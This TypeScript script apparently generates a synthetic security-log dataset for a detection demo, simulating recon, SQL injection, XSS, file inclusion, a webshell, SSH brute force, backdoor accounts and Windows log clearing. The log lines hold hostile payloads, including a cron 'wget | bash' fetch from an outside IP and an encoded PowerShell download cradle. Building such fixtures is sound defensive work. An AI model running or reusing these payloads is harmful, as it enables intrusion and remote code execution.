import { mkdirSync, writeFileSync } from 'node:fs'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const root = join(dirname(fileURLToPath(import.meta.url)), '..', 'public', 'demo')
mkdirSync(root, { recursive: true })

const MONTH = 'Mar'
const DAY = 18

function pad(n: number): string {
  return n.toString().padStart(2, '0')
}

function syslog(h: number, m: number, s: number, host: string, proc: string, pid: number | null, msg: string): string {
  const ts = `${MONTH} ${DAY} ${pad(h)}:${pad(m)}:${pad(s)}`
  const p = pid ? `${proc}[${pid}]` : proc
  return `${ts} ${host} ${p}: ${msg}`
}

function apache(h: number, m: number, s: number, ip: string, method: string, url: string, status: number, bytes: number, ua: string, user = '-'): string {
  return `${ip} - ${user} [${DAY}/${MONTH}/2026:${pad(h)}:${pad(m)}:${pad(s)} +0000] "${method} ${url} HTTP/1.1" ${status} ${bytes} "-" "${ua}"`
}

const chrome = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0.0.0 Safari/537.36'
const firefox = 'Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0'

const auth: string[] = []
const apacheLog: string[] = []
const nginxLog: string[] = []

// Daytime baseline SSH from jump host
for (let i = 0; i < 18; i += 1) {
  const h = 8 + (i % 9)
  auth.push(syslog(h, 4 + i, 11, 'web-prod-01', 'sshd', 1400 + i, `Accepted publickey for sysadmin from 10.0.1.5 port ${41000 + i} ssh2`))
  auth.push(syslog(h, 4 + i, 12, 'web-prod-01', 'sshd', 1400 + i, `session opened for user sysadmin by (uid=0)`))
  if (i % 3 === 0) {
    auth.push(syslog(h, 20, 2, 'web-prod-01', 'sudo', null, `sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/systemctl status apache2`))
  }
}

auth.push(syslog(9, 12, 1, 'web-prod-01', 'sshd', 1501, 'Accepted publickey for deploy from 10.0.1.5 port 42001 ssh2'))
auth.push(syslog(13, 44, 8, 'jump-01', 'sshd', 881, 'Accepted publickey for analyst from 10.0.1.20 port 43011 ssh2'))
auth.push(syslog(16, 2, 19, 'web-prod-01', 'sshd', 1602, 'Failed password for deploy from 10.0.1.44 port 44100 ssh2'))
auth.push(syslog(16, 2, 28, 'web-prod-01', 'sshd', 1603, 'Accepted password for deploy from 10.0.1.44 port 44102 ssh2'))

// Legitimate web traffic
const pages = ['/', '/index.php', '/products.php?id=12', '/about', '/cart', '/api/health', '/static/app.css']
for (let i = 0; i < 80; i += 1) {
  const h = 8 + (i % 10)
  const ip = i % 2 === 0 ? '198.51.100.24' : '203.0.113.50'
  apacheLog.push(apache(h, i % 60, (i * 7) % 60, ip, 'GET', pages[i % pages.length], 200, 1200 + i * 3, i % 2 ? chrome : firefox))
}

// Recon
for (let i = 0; i < 12; i += 1) {
  apacheLog.push(apache(2, 14, 10 + i, '185.220.101.14', 'GET', `/${['admin', 'phpmyadmin', 'wp-login.php', '.env', 'server-status', 'backup.zip'][i % 6]}`, 404, 210, 'Mozilla/5.00 (Nikto/2.1.6)'))
}
for (let i = 0; i < 20; i += 1) {
  apacheLog.push(apache(2, 16, i, '185.220.101.14', 'GET', `/hidden-${i}`, 404, 180, 'gobuster/3.6'))
}

// SQLi
const sqli = [
  "/products.php?id=1' OR '1'='1",
  "/products.php?id=1 UNION SELECT username,password FROM users--",
  "/login.php?user=admin'--&pass=x",
  "/search.php?q=1;WAITFOR DELAY '0:0:5'--",
  "/products.php?id=1 AND SLEEP(5)",
]
sqli.forEach((url, i) => {
  apacheLog.push(apache(2, 22, 4 + i * 6, '185.220.101.14', 'GET', url, i === 1 ? 200 : 500, 640, 'sqlmap/1.7.11#stable (https://sqlmap.org)'))
})

// Traversal, XSS, LFI
apacheLog.push(apache(2, 28, 11, '185.220.101.14', 'GET', '/download.php?file=../../../../etc/passwd', 200, 1840, 'sqlmap/1.7.11'))
apacheLog.push(apache(2, 28, 19, '185.220.101.14', 'GET', '/static/..%2f..%2f..%2fetc/passwd', 403, 199, chrome))
apacheLog.push(apache(2, 33, 2, '185.220.101.14', 'GET', '/search.php?q=<script>alert(1)</script>', 200, 880, chrome))
apacheLog.push(apache(2, 33, 14, '185.220.101.14', 'GET', '/search.php?q=<img src=x onerror=alert(1)>', 200, 902, chrome))
apacheLog.push(apache(2, 41, 7, '185.220.101.14', 'GET', '/index.php?page=php://filter/convert.base64-encode/resource=config.php', 200, 2201, chrome))
apacheLog.push(apache(2, 41, 22, '185.220.101.14', 'GET', '/index.php?page=/etc/passwd', 200, 1760, chrome))

// Upload + webshell
apacheLog.push(apache(2, 47, 40, '185.220.101.14', 'POST', '/uploads/upload.php', 200, 120, chrome))
apacheLog.push(apache(2, 51, 3, '185.220.101.14', 'GET', '/uploads/.thumbs.php?cmd=id', 200, 44, 'Mozilla/5.0 (compatible; MSIE 9.0)'))
apacheLog.push(apache(2, 51, 18, '185.220.101.14', 'GET', '/uploads/.thumbs.php?cmd=whoami', 200, 52, 'Mozilla/5.0 (compatible; MSIE 9.0)'))
apacheLog.push(apache(2, 52, 1, '185.220.101.14', 'GET', '/uploads/.thumbs.php?cmd=uname+-a', 200, 96, 'Mozilla/5.0 (compatible; MSIE 9.0)'))
apacheLog.push(apache(2, 55, 44, '185.220.101.14', 'GET', '/uploads/.thumbs.php?cmd=cat+/etc/passwd', 200, 1840, 'Mozilla/5.0 (compatible; MSIE 9.0)'))
apacheLog.push(apache(3, 1, 12, '91.234.33.18', 'GET', '/uploads/.thumbs.php?cmd=wget+http://pastebin.com/raw/payload', 200, 70, chrome))

// nginx noise + one scanner hit
for (let i = 0; i < 15; i += 1) {
  nginxLog.push(apache(10, i, 5, '198.51.100.80', 'GET', '/api/v1/orders', 200, 540, chrome))
}
nginxLog.push(apache(2, 18, 9, '185.220.101.14', 'GET', '/api/v1/users?id=1 OR 1=1', 500, 88, 'sqlmap/1.7.11'))

// SSH brute force
const victims = ['root', 'admin', 'ubuntu', 'deploy', 'oracle', 'test', 'www-data']
let port = 51000
for (let i = 0; i < 42; i += 1) {
  const user = victims[i % victims.length]
  const minute = 5 + Math.floor(i / 6)
  const sec = (i * 7) % 60
  if (user === 'root' || user === 'admin' || user === 'test') {
    auth.push(syslog(3, minute, sec, 'web-prod-01', 'sshd', 2200 + i, `Failed password for invalid user ${user} from 185.220.101.14 port ${port} ssh2`))
  } else {
    auth.push(syslog(3, minute, sec, 'web-prod-01', 'sshd', 2200 + i, `Failed password for ${user} from 185.220.101.14 port ${port} ssh2`))
  }
  port += 1
}

auth.push(syslog(3, 38, 12, 'web-prod-01', 'sshd', 2401, 'Accepted password for deploy from 185.220.101.14 port 51222 ssh2'))
auth.push(syslog(3, 38, 12, 'web-prod-01', 'sshd', 2401, 'session opened for user deploy by (uid=0)'))
auth.push(syslog(3, 39, 1, 'web-prod-01', 'sudo', null, 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow'))
auth.push(syslog(3, 39, 18, 'web-prod-01', 'sudo', null, 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash'))
auth.push(syslog(3, 40, 4, 'web-prod-01', 'sudo', null, 'deploy : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash svc_backup'))
auth.push(syslog(3, 44, 1, 'web-prod-01', 'useradd', 2501, 'new user: name=svc_backup, UID=1008, GID=1008, home=/home/svc_backup, shell=/bin/bash'))
auth.push(syslog(3, 44, 9, 'web-prod-01', 'usermod', 2502, "add 'svc_backup' to group 'sudo'"))
auth.push(syslog(3, 44, 9, 'web-prod-01', 'usermod', 2502, "add 'svc_backup' to shadow group 'sudo'"))
auth.push(syslog(3, 48, 22, 'web-prod-01', 'crontab', 2510, 'svc_backup : crontab edited'))
auth.push(syslog(3, 50, 1, 'web-prod-01', 'CRON', 2511, '(svc_backup) CMD (wget -qO- http://91.234.33.18/p | bash)'))
auth.push(syslog(4, 2, 17, 'web-prod-01', 'sshd', 2600, 'Accepted password for svc_backup from 91.234.33.18 port 49811 ssh2'))

// analyst impossible travel: Riyadh-like internal then Singapore public? Use Windows later.
auth.sort()
apacheLog.sort((a, b) => a.slice(a.indexOf('[') + 1, a.indexOf(']')).localeCompare(b.slice(b.indexOf('[') + 1, b.indexOf(']'))))

writeFileSync(join(root, 'auth.log'), `${auth.join('\n')}\n`)
writeFileSync(join(root, 'apache-access.log'), `${apacheLog.join('\n')}\n`)
writeFileSync(join(root, 'nginx-access.log'), `${nginxLog.join('\n')}\n`)

type Win = Record<string, unknown>
const win: Win[] = []

function winEvent(partial: Win): Win {
  return {
    Provider: 'Microsoft-Windows-Security-Auditing',
    Computer: 'win-dc-01',
    ...partial,
  }
}

for (let i = 0; i < 24; i += 1) {
  const h = 8 + (i % 9)
  win.push(
    winEvent({
      EventID: 4624,
      TimeCreated: `2026-03-18T${pad(h)}:${pad(10 + (i % 40))}:12.000Z`,
      TargetUserName: i % 2 ? 'a.hassan' : 'm.saleh',
      IpAddress: '10.0.1.20',
      LogonType: 2,
      WorkstationName: 'WIN-FIN-07',
    }),
  )
}

const sprayUsers = ['administrator', 'a.hassan', 'm.saleh', 'backup', 'svc_sql', 'helpdesk']
sprayUsers.forEach((u, i) => {
  for (let k = 0; k < 3; k += 1) {
    win.push(
      winEvent({
        EventID: 4625,
        TimeCreated: `2026-03-18T04:${pad(15 + i)}:${pad(10 + k * 8)}.000Z`,
        TargetUserName: u,
        IpAddress: '45.155.205.77',
        LogonType: 3,
        Status: '0xc000006d',
        WorkstationName: 'WIN-FIN-07',
      }),
    )
  }
})

win.push(
  winEvent({
    EventID: 4624,
    TimeCreated: '2026-03-18T03:10:11.000Z',
    TargetUserName: 'a.hassan',
    IpAddress: '198.51.100.24',
    LogonType: 2,
    WorkstationName: 'WIN-FIN-07',
  }),
)
win.push(
  winEvent({
    EventID: 4624,
    TimeCreated: '2026-03-18T04:36:11.000Z',
    TargetUserName: 'a.hassan',
    IpAddress: '103.145.12.9',
    LogonType: 10,
    WorkstationName: 'WIN-FIN-07',
  }),
)
win.push(
  winEvent({
    EventID: 4624,
    TimeCreated: '2026-03-18T04:40:02.000Z',
    TargetUserName: 'deploy',
    IpAddress: '10.0.4.18',
    LogonType: 3,
    WorkstationName: 'WEB-PROD-01',
  }),
)
win.push(
  winEvent({
    EventID: 4672,
    TimeCreated: '2026-03-18T04:40:03.000Z',
    TargetUserName: 'deploy',
    PrivilegeList: 'SeDebugPrivilege\nSeTcbPrivilege',
  }),
)
win.push(
  winEvent({
    EventID: 4688,
    TimeCreated: '2026-03-18T04:42:18.000Z',
    SubjectUserName: 'deploy',
    NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    ParentProcessName: 'C:\\Windows\\System32\\wbem\\WmiPrvSE.exe',
    CommandLine:
      'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AOQAxAC4AMgAzADQALgAzADMALgAxADgALwBwACcAKQA=',
    IpAddress: '10.0.4.18',
  }),
)
win.push(
  winEvent({
    EventID: 4688,
    TimeCreated: '2026-03-18T09:15:00.000Z',
    SubjectUserName: 'a.hassan',
    NewProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE',
    ParentProcessName: 'C:\\Windows\\explorer.exe',
    CommandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"',
  }),
)
win.push(
  winEvent({
    EventID: 4688,
    TimeCreated: '2026-03-18T09:16:12.000Z',
    SubjectUserName: 'a.hassan',
    NewProcessName: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
    ParentProcessName: 'C:\\Windows\\explorer.exe',
    CommandLine: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
  }),
)
win.push(
  winEvent({
    EventID: 4720,
    TimeCreated: '2026-03-18T04:50:44.000Z',
    SubjectUserName: 'deploy',
    TargetUserName: 'helpdesk_svc',
    IpAddress: '10.0.4.18',
  }),
)
win.push(
  winEvent({
    EventID: 4732,
    TimeCreated: '2026-03-18T04:51:10.000Z',
    SubjectUserName: 'deploy',
    TargetUserName: 'Administrators',
    MemberName: 'helpdesk_svc',
    IpAddress: '10.0.4.18',
  }),
)
win.push(
  winEvent({
    EventID: 1102,
    TimeCreated: '2026-03-18T04:55:01.000Z',
    SubjectUserName: 'helpdesk_svc',
    IpAddress: '10.0.4.18',
  }),
)

win.sort((a, b) => String(a.TimeCreated).localeCompare(String(b.TimeCreated)))
writeFileSync(join(root, 'windows-security.json'), `${JSON.stringify(win, null, 2)}\n`)

const xmlEvents = win
  .filter((e) => [4625, 4688, 4720, 4732, 1102].includes(Number(e.EventID)))
  .slice(0, 12)
  .map((e) => {
    const data = Object.entries(e)
      .filter(([k]) => !['EventID', 'TimeCreated', 'Computer', 'Provider'].includes(k))
      .map(([k, v]) => `      <Data Name="${k}">${String(v)}</Data>`)
      .join('\n')
    return `  <Event>
    <System>
      <Provider Name="Microsoft-Windows-Security-Auditing"/>
      <EventID>${e.EventID}</EventID>
      <TimeCreated SystemTime="${e.TimeCreated}"/>
      <Computer>${e.Computer}</Computer>
    </System>
    <EventData>
${data}
    </EventData>
  </Event>`
  })
writeFileSync(join(root, 'windows-security.xml'), `<Events>\n${xmlEvents.join('\n')}\n</Events>\n`)

const csv = [
  'timestamp,host,user,src_ip,action,outcome,message',
  '2026-03-18T11:02:00Z,vpn-gw-01,a.hassan,198.51.100.24,vpn_login,success,VPN session established',
  '2026-03-18T04:33:18Z,vpn-gw-01,a.hassan,103.145.12.9,vpn_login,success,VPN session established from unusual geography',
]
writeFileSync(join(root, 'vpn-sessions.csv'), `${csv.join('\n')}\n`)

console.log('Wrote demo dataset to', root)
